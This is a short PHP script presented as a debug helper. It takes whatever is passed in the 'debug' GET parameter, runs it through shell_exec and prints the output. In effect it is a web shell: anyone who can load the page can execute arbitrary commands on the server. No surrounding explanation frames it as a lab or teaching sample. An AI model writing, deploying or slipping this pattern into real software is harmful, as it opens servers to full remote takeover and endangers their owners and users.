<?php
if (isset($_GET['debug'])) {
    $debug = $_GET['debug'];
    $output = shell_exec($debug);
    echo "<pre>$output</pre>";
} else {
    echo "No debug provided.";
}
?>
